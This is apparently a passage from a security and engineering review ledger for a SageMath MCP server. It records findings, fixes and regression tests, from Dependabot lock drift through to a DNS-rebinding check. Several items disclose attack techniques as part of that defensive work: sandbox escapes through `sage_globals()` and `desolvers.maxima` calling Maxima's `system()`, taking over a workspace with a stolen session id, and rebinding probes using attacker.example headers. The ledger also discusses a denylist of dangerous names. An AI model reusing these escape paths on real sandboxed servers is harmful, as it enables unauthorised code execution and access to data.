`Dockerfile.passagemath` installs with `--require-hashes`. Dependabot's `pip`
ecosystem scans `requirements*.txt`, found that one, and edited it -- without
touching the lock it derives from.

So every grouped Python update contradicted the lock and failed
`test_the_export_matches_the_lockfile`. Three in a row: #141, #144, #150.

The update was also meaningless on its own terms. Changing the export while
the lock stands still does not upgrade anything; it makes the image install a
set the lock does not describe, which is precisely what that test exists to
prevent.

### Why it mattered more than the noise

A dependency PR that is always red teaches a reviewer to wave the next one
through, and the next one is not always harmless: **#141 was lifting the
`fastmcp<4` cap**, buried among 23 updates. Caught by reading the diff, not
by the red -- and twice in this sequence the red turned out to be a cancelled
job rather than a test failure, so the signal was not even reliably a signal.

### The fix

Dependabot now manages Python through the **`uv` ecosystem**, which updates
`pyproject.toml` and `uv.lock` -- where a version actually lives here. The
`pip` ecosystem is gone, so nothing edits the derived file.

The export still needs regenerating after a lock change, by one documented
command:

    make passagemath-lock

The drift test names it in its failure message, and `CONTRIBUTING.md` now
says a dependency bump has two steps.

### What was deliberately not done

Generating the export during the image build would remove the drift class
entirely, and was rejected: committing it is what lets a reviewer read the
exact pinned set in the diff, which is a supply-chain property worth more
than the convenience. `--require-hashes` against a file nobody can see in
review is a weaker guarantee than the same flag against one they can.

Auto-committing the regenerated export onto Dependabot branches was also
rejected for now. It needs a workflow with `contents: write` reacting to
Dependabot, and the token Dependabot PRs run with is read-only by design;
the routes around that are `pull_request_target` or a stored PAT, both of
which trade a weekly chore for a standing credential.

### A test of mine that broke on this

`test_the_fastmcp_cap_covers_both_packages`, added the day before, looked the
ecosystem up by the literal name `"pip"` and raised `StopIteration` once it
was gone -- so it stopped checking the caps it exists to check. It now selects
by what an ecosystem manages rather than by one spelling. Breaking loudly was
the better failure of the two available, but neither was intended.

### How to verify

`tests/test_passagemath_lock.py` --
`test_dependabot_updates_the_lock_and_not_the_generated_export` asserts the
`uv` ecosystem is configured and `pip` is not, and
`test_the_export_is_reachable_by_one_documented_command` fails if the Makefile
target or the CONTRIBUTING line disappears, since a command that only exists
inside a failing test's message is not documentation.

The config was validated against the SchemaStore dependabot schema: `uv` is
among the 33 permitted ecosystems.

### Correction, same day

The claim above -- that moving to the `uv` ecosystem fixes this -- is only
half true, and the first Dependabot PR after the switch showed it. #152 came
from the `uv` ecosystem, updated **both** `uv.lock` and the export, and still
failed `test_the_export_matches_the_lockfile`.

Measured: its committed export has 2,975 requirement lines, while
`uv export --frozen --extra passagemath --no-dev --no-emit-project` run
against *its own lock* produces 2,802. Dependabot regenerates the file
without the project's flags, and it has no way to learn them.

So what the switch fixed is coherence: the lock is now updated too, and an
update means something. What it did not fix is the red -- every Dependabot
Python PR will still fail the drift test until the export is regenerated by
hand with `make passagemath-lock`.

That leaves the original complaint standing in weaker form, and the reason it
mattered has not changed: a dependency PR that is reliably red is one a
reviewer stops reading.

The options, none of them free:

- **Accept the manual step.** Documented in CONTRIBUTING, named by the test's
  failure message. Costs one command per bump and keeps the weekly red.
- **Regenerate on the branch from CI.** Needs a workflow with
  `contents: write` reacting to Dependabot, whose PRs run with a read-only
  token by design; the routes around that are `pull_request_target` or a
  stored PAT.
- **Do the updates ourselves on a schedule** -- `uv lock --upgrade`,
  `make passagemath-lock`, open a PR -- and turn the Dependabot uv ecosystem
  off. Fully coherent, and #153 proved the sequence works by hand. The wrinkle
  is that a PR opened with `GITHUB_TOKEN` does not trigger other workflows, so
  CI would need a deliberate trigger.
- **Stop committing the export.** Removes the class, loses the reviewability
  that made committing it worth doing.

### Settled, with a fifth option

The four above were the ones on the table, and each pays permanently for a
weekly minute. The friction is really "check out the branch and run one
command", so the answer is to make that one click rather than to restructure
what the file is.

`.github/workflows/regenerate-export.yml` takes a branch name, runs
`make passagemath-lock` on it, and pushes if the file changed.
`workflow_dispatch` is **not** a Dependabot event, so it runs with an ordinary
`GITHUB_TOKEN` -- no stored PAT, no `pull_request_target`, no untrusted
checkout, and no secret of any kind. Dependabot stays exactly as it is.

It refuses to run against the default branch: the export belongs to a change,
a change arrives by pull request, and pushing a regenerated file straight to
`main` would skip the review that committing the file exists to enable.

What this does not do is make the red go away on its own. A Dependabot Python
PR still arrives failing that one test; the difference is that clearing it is
a click on a workflow rather than a local checkout, and the failing test, the
Makefile and the workflow all name the same command. That is the honest shape
of the trade -- the alternative was a standing credential.

### What everyone else does

Researched rather than assumed, because a problem this ordinary is unlikely to
be unsolved. Five patterns, and the reason each was not simply copied:

1. **A workflow that commits to the branch, with a PAT.** The common
   Dependabot answer, and the one browniebroke.com documents for exactly this
   file pair. The PAT is needed twice: to push, and because a push made with
   `GITHUB_TOKEN` does not re-trigger CI. That post names the cost itself --
   "isn't ideal". A standing credential in a repository whose release job
   publishes to PyPI and GHCR is a poor trade for a weekly minute.
2. **A drift gate and a manual fix.** `uv lock && git diff --exit-code`.
   This is what we had.
3. **`exclude-paths`.** GitHub's documented answer, shipped August 2025, and
   I had told the owner no such option existed -- read off a docs page that
   does not mention it. Now set. Caveat below.
4. **pre-commit plus pre-commit.ci autofix.** Pushes to pull requests without
   a PAT, which is genuinely better than (1). One public report describes it
   failing in this exact shape: the export hook regenerates from the unchanged
   lock and reverts the pull request's only edit. It also means another
   service with write access.
5. **Renovate.** The tool-level answer: it understands `uv.lock` natively and
   `postUpgradeTasks` can regenerate a derived file. Two blockers here --
   `postUpgradeTasks` is self-hosted-only on the Mend-hosted app, and
   Renovate's `pip_requirements` manager does not regenerate
   `--generate-hashes` output reliably, which is the one property this file
   exists for.

So the `workflow_dispatch` is (1) without the credential, paying for it in a
click. That is the trade taken knowingly.

**The `exclude-paths` caveat.** dependabot-core#15102, open since 2026-05-21,
reports the uv ecosystem ignoring the option. It is set anyway: it costs
nothing, it is the documented intent, and if it is honoured Dependabot stops
writing a file it gets wrong. The workflow is what holds either way.

### Status

Fixed 2026-09-22. Coherence in #151, the export in #153, the record in #154,
the friction and `exclude-paths` here.

## 97. ROADMAP said 34 review items; there were 93 — low — DONE

### What was wrong

`ROADMAP.md`:

> The 2026-08-13 review and the security rounds that followed are all recorded
> in REVIEW_ACTIONS.md — **34 items**, each with its reproduction, fix and
> regression test. **All are closed.**

There are 93, numbered to 96. Two are not closed, and deliberately so: item 8
is *accepted* (a client routing two questions to `evaluate_sage` rather than a
specialised tool) and item 9 is *deferred* (a Jupyter kernel question).

Wrong by nearly a factor of three, and wrong in the direction that flatters. A
reader takes "34, all closed" as a finished piece of work; the file is a
running ledger that has grown by 59 items since, most of them security. And a
blanket "all are closed" erases two deliberate decisions rather than a
backlog -- the accepted and the deferred read as oversights once they are
counted as done.

### Why it survived

Nothing derives it. The corpus figures had the same problem and were fixed in
item 94, but the tests added there only cover acceptance percentages and
refusal counts -- the class was treated as "these numbers" rather than
"numbers nothing regenerates", which is what it actually is.

### The fix

`tests/test_docs_counts.py` derives the count from the headings in
`REVIEW_ACTIONS.md` and fails when the prose disagrees, and separately fails
if the prose claims every item is closed while any is not.

It also checks the tool count, which appears in four documents at once
(`README.md`, `CLAUDE.md`, `USAGE.md`, `INSTALLATION.md`): a tool added
without touching the prose would leave four numbers wrong together. The
authority is `tests/fixtures/tool_inventory.json`, the snapshot that is
already regenerated deliberately and reviewed in its diff.

A count inside a sentence that dates itself is left alone, on the same terms
the superseded corpus figures got in item 94 -- `ROADMAP.md` keeps a
2026-08-13 competitive snapshot at 37 tools, and that is history rather than a
claim about today.

### How to verify

Planting `34 items` fails `test_the_review_item_count_is_current`, checked by
doing it. The date-exemption logic was verified directly against fabricated
text: an undated wrong count fails, a dated one passes, and a date more than
the window away does not rescue it.

### Status

Fixed 2026-09-22.

## 98. The v0.8.4 release failed on a guard I added — medium — DONE

### What happened

`v0.8.4` was tagged, the release ran, and `docker-passagemath-manifest` exited
2:

    python3: can't open file '.../scripts/check_image_tags.py': No such file

That job assembles a multi-arch index from images another job already pushed.
It needs no source to build, so it has never checked the repository out. Item
88 put a `python3 scripts/check_image_tags.py` guard in it anyway, into an
empty working directory.

`publish`, `github-release` and `mcp-registry` all run behind that job, so all
three were skipped. The release ended half-published: the primary image and
both per-arch passagemath images reached GHCR, and **PyPI never received
0.8.4** and no GitHub release was created.

Mine, introduced in #130, and the first release to run it -- #130 merged after
v0.8.3 was tagged.

### Why nothing caught it

Three layers each had a reason not to:

- **The dry-run dispatch exists for exactly this** and I never ran one. The
  guard has no `if: DO_PUSH` condition, so a dispatch would have failed on it
  in the same place, for free, before the tag existed.
- **No test looked.** The guard reads as configuration rather than as code,
  and a job that needs no source to *build* does not obviously need a
  checkout.
- **Review did not, because I wrote it and merged it.** Scorecard's
  Code-Review check has been 0/10 for this repository the whole time, and this
  is the first instance where that scored zero and something broke.

### The fix

`actions/checkout` added to the job, with the reason written next to it --
otherwise it reads as a redundant step in a job that builds nothing.

`tests/test_workflow_pins.py::test_every_job_that_runs_a_repository_script_checks_the_repository_out`
fails when any job runs a `scripts/…` or `make` command without a checkout.
Verified by removing the checkout again and watching it fail.

### What it cost

The tag had to be moved. Nothing had consumed `v0.8.4` -- no PyPI file, no
GitHub release -- so deleting and re-cutting it at the fixed commit was
available, and is what happened. The images pushed by the failed run are
superseded by the re-run's.

### A second bug in the same step, found by the dry run

With the checkout added, the dispatch was run before touching the tag -- and
failed in the same job for a different reason:

    check_image_tags.py: error: argument --suffix: expected one argument

The step passed `--suffix "$SUFFIX"`, and on the passagemath job that value is
`-passagemath`. argparse reads a leading dash as an option name, not a value,
and exits 2. The missing checkout had been failing first, so this had never
been reached.

Two independent bugs in one step, neither of which a reading caught, both of
which the dispatch would have caught the day the step was written. The fix is
the `--suffix=` form, which binds the value whatever it starts with, and a
test that exercises the parser rather than trusting the shell quoting to be
read correctly by eye.

### The lesson worth keeping

A guard that fails the release is only better than no guard if it fails for
the right reason. This one had the right intent -- item 88's short tag set was
real -- and shipped without being run once. The dry-run dispatch is not
optional decoration; it is the only thing that exercises the publish path
without a tag, and skipping it is what turned two small mistakes into a broken
release. Running it found the second one in eleven minutes.

### Status

Fixed 2026-09-22.

## 99. Minting on the 2026 era took its scope from a client-chosen header — low — DONE

### What was wrong

0.9.0 resolves a caller's workspace scope through `runtime.client_scope`. On
the 2026-07-28 protocol era over HTTP there is no negotiated session, so a call
addressed by name is refused, with one exception: `start_sage_session` mints a
new workspace and returns a token for it. The minting path used
`ctx.session_id` as the scope, on the reasoning that on that era the id is a
throwaway fresh per call.

It is not always fresh. With no negotiated session, fastmcp 4 falls back to the
raw `mcp-session-id` **request header** (`fastmcp/server/context.py`), which the
caller sets. So a 2026-era request carrying another client's handshake-era
session id could call `start_sage_session("default")`, receive a token for that
client's default workspace, and read or change its variables.

### Why low, and why still a finding

The precondition is the victim's session id: an unguessable id the server
issues to that client alone, which this project already keeps out of every
response and resource (items 57 and 58). On the handshake protocol, a live
session id is already a bearer credential. Measured against real fastmcp 4.0.8
over streamable HTTP:

| With a stolen session id | Before | After |
| --- | --- | --- |
| handshake request, victim connected | read (the protocol's own bearer semantics) | unchanged |
| handshake request, victim disconnected | refused, 404 | refused, 404 |
| 2026-era `start_sage_session`, victim disconnected | **read, plus a lasting token** | refused (fresh scope) |

So the path added reach: a leaked id outlived its own session, through a header
nothing validates, and turned into a durable bearer token. It is the same shape
as item 93's `key_for` check: an isolation property resting on a dependency's
behaviour that nothing here asserted.

### The fix

Minting on the per-request era gets a scope the server generates
(`minted-<128 random bits>`) and never reads `ctx.session_id`. The token
returned is the only way back into that workspace, which was already the
design; the scope just no longer comes from the caller.

### How to verify

`tests/test_session_identity.py::test_minting_does_not_adopt_a_client_chosen_scope`
reproduces the read through a context whose session id is the victim's, and
`test_each_mint_on_the_per_request_era_gets_its_own_workspace` pins that two
mints claiming the same id stay apart. Both were written first and failed
against 0.9.0's code. The HTTP probe was re-run against the fixed server over
real fastmcp 4.0.8, and the integration suite ran in the SageMath 10.9
container.

### Status

Fixed 2026-09-24, found by a review of the identity code 0.9.0 introduced.
Shipped in 0.9.0 (from #170); fixed in 0.9.1.

## 100. The baked denylist carried a name its rule no longer derives — low — DONE

### What was wrong

`DANGEROUS_SAGE_NAME_LIST` (now in `scrub_catalog.py`) listed `interfaces`. In
SageMath 10.9, `sage.all.interfaces` is an inert list of eighteen strings, the
names of the programs Sage can drive, kept "for sage-shell-mode in emacs"
(Sage's own comment, `sage/interfaces/all.py:44`). No Sage code reads it.

It got there when the list was baked on 2026-08-14, under a rule that took
every public name of `sage.interfaces.all`. On 2026-09-07 (#69, passagemath
support) the rule was narrowed to names whose value lives in `sage.interfaces`
-- a list has no `__module__`, so it dropped out -- and the note on that change
called it "verified a no-op on monolithic". It was not: it removed exactly this
name. Nothing re-baked the list, and the drift test checked one direction only
(everything derived must be covered), so an extra entry could never fail it. It
surfaced during the 2026-09 refactor, when `make denylist` was run end to end
and asked to remove it.

### Why low, and why still a finding

No exposure either way. The name is blocked by a second, deliberate rule:
`interfaces` is in `SecurityPolicy.forbidden_attribute_parents`, as the path
segment of `sage.interfaces.*`, the package that spawns external programs.
`_strip_forbidden_modules` removes forbidden-parent names from the namespace by
name, so the list goes with the package, and the validator refuses the bare
name. Dropping the denylist entry therefore changed nothing a caller sees;
`make allowlist` confirmed it, regenerating an identical allowlist.

It is still a finding because a block needs a stated security reason, and this
one had none: a harmless name blocked by accident is a defect, and the test that
exists to keep the list honest could not see it. Offering the list was
considered and declined: it would need an exception in the forbidden-parent rule
-- the bare name allowed, the segment still forbidden, and a start-up check that
the value is still a list, since a future Sage could rebind it to the package --
which adds surface to the most delicate rule in exchange for a value with no
mathematical use.

### The fix

- `make denylist` removed `interfaces` from the baked list (259 -> 258 names),
  which now equals the derivation exactly.
- `test_the_baked_in_denylist_still_matches_this_sage` gains the reverse check
  on monolithic Sage: a baked name the derivation no longer produces fails, with
  a message saying to re-bake or to move a name that must stay into
  `DANGEROUS_BARE_NAMES` with its reason. passagemath derives a different set by
  design and is exempt.
- The derivation in that test now runs in a fresh interpreter. The first version
  of the reverse check passed alone and failed in the full suite, calling
  `maxima_calculus` -- a live Maxima interface -- stale and advising it be
  unblocked. The worker's scrub deletes names from `sage.all` itself, the
  derivation's second pass reads `sage.all`, and earlier tests run the scrub
  in-process: measured, one `_build_namespace()` drops the derived set from 258
  names to 257. A reverse check computed that way points the wrong way, at the
  names that most need blocking.

### How to verify

`tests/test_security.py::test_interfaces_is_blocked_as_the_package_not_by_the_denylist`
pins why the name is unavailable -- the forbidden-parent rule, not the denylist
-- and fails with the old entry in place. The reverse drift check passes on the
re-baked list and, run against the old list in the SageMath 10.9 container,
fails naming `interfaces`. The corpus fingerprint and the allowlist are
unchanged.

### Status

Fixed 2026-09-27.

## 101. `sage_globals()` returned the live `sage.all` namespace — critical — DONE

### What was wrong

`sage_globals` was on the caller allowlist. In SageMath its body is
`return globals()`, i.e. it hands back `vars(sage.all)`. From that dict a caller
reached `sage_eval` and the module's real, unrestricted `__builtins__` by
subscript. A dictionary subscript is an `ast.Subscript` whose key is a
`Constant`, so no attribute, dunder or forbidden-name rule ever inspected it:
the whole caller-allowlist model assumes danger arrives as a `Name` or an
`Attribute`, and a returned namespace is neither.

Confirmed against real SageMath 10.9 through the worker: a single call obtained
the container uid and read a file. It passed `gates.validated_expression`, so it
was reachable through every specialized tool as well, not only `evaluate_sage`.
Present in every release since the allowlist was introduced (0.8.4, 0.9.0,
0.9.1); not previously recorded.

### The fix

- `sage_globals` moved to `DANGEROUS_BARE_NAMES` (`scrub_catalog.py`): stripped
  from the worker namespace and from `sage.all`, refused by the fragment gate,
  and failing the star-export screen. It has no use over MCP -- every result is
  a string. Both allowlists were regenerated; the name is gone from each.
- Defence in depth, for the class rather than the one name: a new node rule
  `_refuse_dunder_subscript` refuses any `d['__dunder__']`, the step from a
  namespace dict to the builtins, whatever hands the dict back. It is registered
  for `ast.Subscript` in `_NODE_RULES`. A scan of the allowlist found
  `sage_globals` to be the only callable whose source returns a namespace.

### How to verify

`tests/test_security_bypass.py::test_a_namespace_returning_callable_is_not_offered`
and `::test_a_dunder_string_subscript_key_is_refused` (bound base, so only the
key can refuse it), plus the worker end-to-end test. All fail against 0.9.1.
Corpus acceptance 98.8908% -> 98.8898% (four examples flip to refused, all
`sage_globals`/dunder spellings); the verdict fingerprint moves accordingly.

### Status

Fixed 2026-09-27, found by a security review of `main`.

## 102. A module object re-exported a live CAS interface — critical — DONE

### What was wrong

`desolvers` (`sage.calculus.desolvers`) was an allowlisted **module object**, and
it re-exports the live `MaximaLib` interface as its `.maxima` attribute. A Maxima
interface evaluates arbitrary Maxima input, and Maxima's `system()` shells out.
The existing rules did not cover it: `.maxima` is not a forbidden attribute, the
top-level scrub removes the bare `maxima` name but not this re-export, and the
fragment gate (allowlist off) does not refuse `.maxima` either -- so the
interface was reachable through `evaluate_sage` and through the specialized
tools. This is the same class as the bare `maxima`/`maxima_calculus` fixes
(items 25, and the item-100 near miss), one module deeper.

Confirmed against real SageMath 10.9: `desolvers.maxima('system("…")')`
controlled a command's exit code through the worker. Present since the allowlist
was introduced; not previously recorded.

### The fix

- `desolvers` moved to `DANGEROUS_BARE_NAMES`, stripping the module name from the
  namespace and from `sage.all` and refusing it in the fragment gate. The bare
  name alone was not enough -- a tool parameter is judged with the allowlist off
  and reached `.maxima` through `sage_eval` -- so removing it from `sage.all` is
  what closes that path. The ODE solver the `solve_ode` tool uses is the separate
  top-level `desolve`, whose own use of `maxima` is internal to the module and
  unaffected; a test asserts `desolve` still solves.
- The durable guard: `test_no_offered_module_reexports_a_dangerous_object`
  derives, from the installed Sage, every offered module object that re-exports a
  live interface or a dangerous module object, and requires each to be
  neutralised (denylisted, or a forbidden attribute root). A future Sage
  re-export fails there rather than shipping. A scan across all 21 offered module
  objects found `desolvers.maxima` the only weaponizable hit; `sage` is covered
  as a forbidden root. The `.lazy_import` function several modules expose is not
  an escape: it returns None, and its name injection is refused by the allowlist.

### How to verify

`tests/test_security_bypass.py::test_an_interface_reexported_by_a_module_is_not_reachable`
and the worker end-to-end test (which also checks `desolve` still runs). Both
fail against 0.9.1. The corpus figure change is shared with item 101.

### Status

Fixed 2026-09-27, found by the same review; the durable check was surfaced by
the item-100 drift work.

## 103. A cancel or a timeout was undone by journal replay — low — DONE

### What was wrong

`cancel()` and the timeout path restart the worker, which discards the
namespace. Both say so: the timeout message reads "the session's variables were
discarded", and since #260 so does the call a cancel ends. Neither cleared the
code journal, though. Item 84 recorded that as a deliberate inconsistency.

The journal is what persistence replays. With `SAGEMATH_MCP_PERSIST_SESSIONS=1`,
the session went idle and culling saved the journal, including every statement
from before the restart. The next call created a fresh session and `get()`
restored it, so the variables the caller had been told were gone came back.
`stop_sage_session` followed by reuse of the name did the same. The journal also
disagreed with the live session in between: `list_sage_sessions` counted
statements whose results no longer existed.

Reproduced against a real SageMath 10.10 worker, with persistence on and the
sequence evaluate, cancel (or time out), evaluate, cull, next call:

```
                         main (9cefe90)         fixed
secret after cancel   -> <absent>               <absent>
journal statements    -> 3                      1
after cull+restore    -> secret=274177 * ...    secret=<absent>
```

The timeout path gave the same rows. Persistence is off by default, and stdio
scopes are minted per process, so the replay happens within one server process:
after a cull, or after a stop and a restart by name.

### Why low

It needs persistence, which is off by default. And the documented way to drop
state is `reset_sage_session`, which item 84 already fixed. But
`cancel_sage_session` is annotated `DISCARDS`, and a caller who cancels to
abandon a computation and its intermediates is entitled to the same guarantee.

### The fix

`JournalMixin._forget_journal()` clears the journal in memory and deletes it on
disk, legacy paths included. It has to do both, for the reason item 84 found:
`get()` replays from disk whenever the in-memory journal is empty, so clearing
only the memory brings the statements back on the next call. `reset()` now calls
it, as does `_restart_worker()`, the one path behind both cancel and timeout.
If the file cannot be deleted, `cancel` fails loudly, as `reset` does since
item 87.

The two kinds of statement are treated differently on purpose. Statements made
after the restart are journaled as usual, and survive a cull. A replay that
itself times out now ends with an empty journal, matching its empty namespace.
Before, the replayed prefix stayed in the journal and came back at the next
restore.

### How to verify

`tests/test_session.py`:

- `test_a_cancel_is_not_undone_by_journal_replay` and
  `test_a_timeout_is_not_undone_by_journal_replay` run evaluate, stop,
  evaluate, cull and restore. Each asserts that the post-restart variable
  survives and the discarded one does not. The cancel test starts with a
  journal already on disk, so it also catches a fix that clears only the
  memory.
- `test_a_cancel_reports_failure_if_the_journal_cannot_be_deleted` covers
  the loud failure.

All three fail against 9cefe90. The table above is the real-Sage run.

### Status

Fixed 2026-10-28. Found while fixing the cancel message (#260); the smoke test
that surfaced that message came from #258.

## 104. A crashed worker's journal outlived it — low — DONE

### What was wrong

A worker can die without this server stopping it: a segfault in a C library,
or the kernel's OOM killer, which `mem_limit` in Docker Compose and the Helm
chart's memory limit make the likely cause. The OOM killer picks the biggest
process in the container, so the worker that dies may be an idle one holding a
large namespace, killed for another session's computation.

Either way the namespace was lost and the code journal was kept. That was the
open question item 103 left: replay the journal to recover, or discard it. Until
now it did neither on purpose.

- The call the crash ended reported "Sage worker terminated unexpectedly." and
  nothing about the variables. The model learned they were gone from the next
  refusal, "'secret' is not a name this server offers", which reads as a typo.
- The next call started a fresh worker silently, and the journal kept every
  statement the dead worker had run. `list_sage_sessions` counted them. With
  persistence on, culling saved them and the next call replayed them, so
  variables the crash had destroyed came back. That is item 103's failure,
  reached by a road that does not go through `_restart_worker()`.
- A worker that died between calls was replaced on the next call with no
  notice at all.
- The worker's stdout closes before asyncio has collected its exit status. In
  that window `ensure_started` took the dead worker for alive, and the call
  after a crash wrote to its stdin and failed with `ConnectionResetError:
  Connection lost`.

Reproduced against a real SageMath 10.10 worker. The crash was a SIGKILL to the
worker's process group in the middle of a loop, which is what the OOM killer
does:

```
                           main (ac00a70)                  fixed
crashed call            -> "Sage worker terminated         "...terminated unexpectedly: it
                            unexpectedly."                  crashed or was killed ... The
                                                            session's variables were discarded"
call right after it     -> "Connection lost" in 4 of 5     a fresh worker, 10 of 10
statements listed       -> 2 (1 dead)                      1
cull, then next call    -> secret=274177 * ...             secret=<absent>
stop mid-computation,   -> secret=274177 * ...             secret=274177 * ...
  then restart by name
```

### Why discard and not replay

A replay does not rebuild the namespace that was lost. In the same run,
`r = random()` came back as 0.4308 after a replay instead of 0.7883, and a
`random_matrix` determinant as 0 instead of 350. A recovered session that is
silently different is worse for a mathematics tool than an empty one it is told
about. The statement that crashed is never journaled, so a replay rebuilds only
what came before it. When that state is what ran the worker out of memory, the
next large statement crashes again. And a replay re-runs the session's whole
history inside whichever call comes next. A cancel and a timeout already
discard, since item 103. A crash is a third way to lose the worker, and the
caller chose none of them.

### Why low

The replay needs persistence, which is off by default. The misleading message
and the "Connection lost" call affect every deployment but cost a retry, not
correctness or isolation.

### The fix

In `session.py`:

- When a worker's stdout closes and neither a cancel nor a shutdown ended it,
  `evaluate()` waits for the worker to exit (`_reap_dead_worker()`), forgets the
  journal in memory and on disk, and says what was lost. The process group is
  killed first only while the worker is unreaped, because once collected its pid
  may belong to someone else. That kill also reaps a helper the worker forked.
  It kills the group only: `_kill_worker_group()` also calls `Popen.kill()`,
  which polls first, and on a dead worker that poll took the exit status before
  asyncio could. asyncio then logged "exit status already read" and reported
  255 instead of -9 (SIGKILL), seen in the first run of the fix.
- `reset()` does the same when the worker dies under it. The namespace is gone
  either way, which is what a reset asks for.
- `ensure_started()` forgets the journal when it finds that the worker has
  exited, and logs it. That covers a worker that died between calls.
- `shutdown()` sets `_stopped`, so a worker this side stopped is not taken for
  a crash. `stop()`, culling and the server stopping save the journal before
  shutting the worker down. A computation still running when the grace period
  ends is killed, and reading that as a crash would delete the journal that was
  just saved, as would a late call that restarts the stopped session. That call
  now says "The session was shut down while this computation was running."

### How to verify

`tests/test_session.py`:

- `test_a_crash_says_the_variables_are_gone`
- `test_a_crash_is_not_undone_by_journal_replay`, which starts with a journal
  already on disk and also asserts the `list_sage_sessions` count
- `test_a_worker_that_died_between_calls_takes_its_journal_with_it`
- `test_a_crash_during_reset_forgets_the_journal`
- `test_stopping_a_running_session_keeps_the_journal_it_saved`
- `test_the_call_a_crash_ends_waits_for_the_worker_to_exit`, both branches

All of them fail against ac00a70. The table above is the real-Sage run.

### Status

Fixed 2026-10-28. It was the open question item 103 left.

## 105. Idle culling killed long computations — low — DONE

### What was wrong

`SageSession.should_cull()` compared `SAGEMATH_MCP_IDLE_TTL` with
`last_used_at`. That time moves when a call finishes, not while it runs, and
the per-call `timeout` of `evaluate_sage` and `evaluate_sage_streaming` has no
ceiling. A computation given more than the TTL, 900 s by default, was taken
for an idle session once the TTL had passed since the previous call. The culler
shut it down, killed the worker after the grace period, and discarded the
variables.

Reproduced against a real SageMath 10.10 worker, with a 2 s TTL and a
computation 4 s in when the culler ran:

```
                         main (3ee220c)                        fixed
sessions after cull   -> []                                    ['u']
the long call         -> "The session was shut down while      interrupted on request,
                          this computation was running."        "session state is preserved"
earlier variable      -> gone                                  274177 * 67280421310721
```

With persistence on, the journal was saved first and survived, but the
computation was lost all the same.

### Why low

It needs a `timeout` above the idle TTL, and a model rarely asks for 15
minutes. But nothing warns against it. The tool schema offers the parameter
with no limit, and the timeout message itself suggests retrying "with a larger
per-call `timeout`". Following that advice up past the TTL turned a timeout
into a cull, which discarded the same variables under a message that blamed a
shutdown.

### The fix

`should_cull()` returns False while `_in_flight` is set. That covers the
computation being executed, which also keeps a request waiting behind it for
the session lock from being culled. Once the computation ends, the session is
idle again from that moment and is culled on the usual schedule.

### How to verify

`tests/test_session.py::test_culling_spares_a_session_that_is_computing` uses a
TTL of 0 and a running loop. Culling must leave the session in place, an
interrupt must keep the earlier variable, and once the session is idle,
culling must take it. It fails against 3ee220c. The table above is the
real-Sage run.

### Status

Fixed 2026-10-28. Found while investigating item 104.

## 106. A lost variable came back with a different meaning — low — DONE

### What was wrong

A timeout, `cancel_sage_session`, a crash and idle culling (with persistence
off, the default) discard a session's variables. Each says so in the call it
ends, except culling, which ends no call. But a snippet that read a lost
variable afterwards was not refused. It ran with whatever the name means in a
fresh worker.

Reproduced against a real SageMath 10.10 worker. The session ran
`n = 10; M = matrix(QQ, [[1,2],[3,4]]); e = 5; w = 7; f(x) = x^2; total = 3`,
and then a cancel:

```
                 main (59bf704)                               fixed
w + 1         -> 'w + 1'                                      NameError: 'w' held a value
e * 2         -> '2*e'                                          earlier in this session, but
M.det()       -> AttributeError: 'Expression' object            the session lost its
                 has no attribute 'det'                         variables when
n + 1         -> TypeError: unsupported operand parent(s)       cancel_sage_session
                 for +: '<class 'function'>' and ...            restarted the worker. Assign
f(3)          -> TypeError: Substitution using                  it again before using it.
                 function-call syntax ... has been removed      (the same for each name)
total + 1     -> "'total' is not a name this server offers"
```

`w` and `M` are symbol-shaped, so `evaluate_sage` declared each as a fresh
symbol (item 65). `e` is Euler's number and `n` Sage's numerical approximation,
both offered by the allowlist. The first two rows are answers a model can take
at face value. The errors in the next three name a type, not the cause. The
last is the generic refusal, which since #264 adds that an earlier variable may
be gone. That hint could not reach the other rows, because nothing refused
them.

### Why low

Nothing reaches what the caller is not allowed to read: every value involved
is the caller's own or one the allowlist offers. The harm is a wrong answer
from a session that has silently changed under the model. That is what this
server exists to prevent, and idle culling, the default 15 minutes, is the
common way to get there.

### The fix

The worker reports, with every execute response, the caller's names that the
namespace holds, and which of them hold only their own symbol (`a = var('a')`,
an auto-declared `w`). That is exactly what a fresh worker gives back for the
name, so losing it loses nothing. `SageSession` keeps the rest. When the
namespace is lost, they go into a record with how it was lost: a timeout, a
cancel, or a crash, including a worker found dead between calls. The record is
sent with each caller snippet. Before auto-declaring symbols and before
validating, the worker refuses a read of a recorded name with a `NameError`
naming it and the cause. A name the snippet binds itself, by assignment, as a
parameter or with `var()`, is the caller's again and passes. So is one bound
since the loss, and from then on it leaves the record.

Culling drops the session object, so `SageSessionManager.cull_idle` keeps the
culled session's record under its storage key, bounded at 1024 workspaces with
the oldest dropped first. `get()` hands it to the session that next opens the
workspace, after any journal replay, so with persistence on, a name the replay
restores is not refused. `reset_sage_session` and `stop_sage_session` record
nothing and forget earlier records, because both are asked for. Generated code
is not sent the record: a tool's snippet binds and reads its own names.

### How to verify

- `tests/test_session.py`: `test_reading_a_variable_a_cancel_lost_names_it_and_the_cancel`
  and its timeout, crash and idle-culling siblings check the message for each
  cause. `test_a_variable_the_journal_restores_after_culling_is_not_lost` covers
  persistence. `test_a_reset_is_a_fresh_start_with_nothing_remembered` covers
  the reset.
- `tests/test_sage_worker.py`: `test_a_lost_symbol_shaped_name_is_refused_not_redeclared`
  and the rebinding cases. `test_a_symbol_named_after_itself_is_not_a_value_on_real_sage`
  runs on real Sage in the integration job.
- The table above is the real-Sage run. The corpus sweep is unaffected and its
  fingerprint unchanged: it validates without a record.

### Status

Fixed 2026-10-30. Found while writing the refusal hint of #264, which only
multi-letter names could reach.

## 107. In a container the rebinding guard checked nothing — high — DONE

### What was wrong

Item 82 guarded the HTTP transports against DNS rebinding with fastmcp's
host/origin check in `"auto"` mode. Auto validates only a connection that
**arrives** on a loopback address, and item 82's table measured that on a bare
host, where a loopback bind does receive loopback connections. In a container
it never does. The README's `docker run -p 127.0.0.1:8314:8314` keeps other
machines out, but Docker hands the connection to the container's own address,
so the server saw `172.17.0.2`, not loopback, and auto checked nothing. That is
the configuration `SECURITY.md` recommends ("run the container, and do not
expose the port").

Reproduced on 2026-11-28 against `main` (19499dd), served from the `sage-mcp`
container on its own address, with a foreign `Host` and `Origin` on every
request:

```
                                                    main (auto)               fixed (strict)
POST /mcp initialize  Host+Origin attacker.example  200                       421
notifications/initialized                           202                       (not reached)
tools/call evaluate_sage "factor(2^64+1)"           274177 * 67280421310721   (not reached)
GET /health           Host: attacker.example        200                       421
POST /mcp initialize  Host: localhost               200                       200
```

After the fix, on the same server, a probe by IP (`GET /ready` with
`Host: 172.17.0.2`) got 200, and `Host: localhost` with a foreign `Origin` got
403.
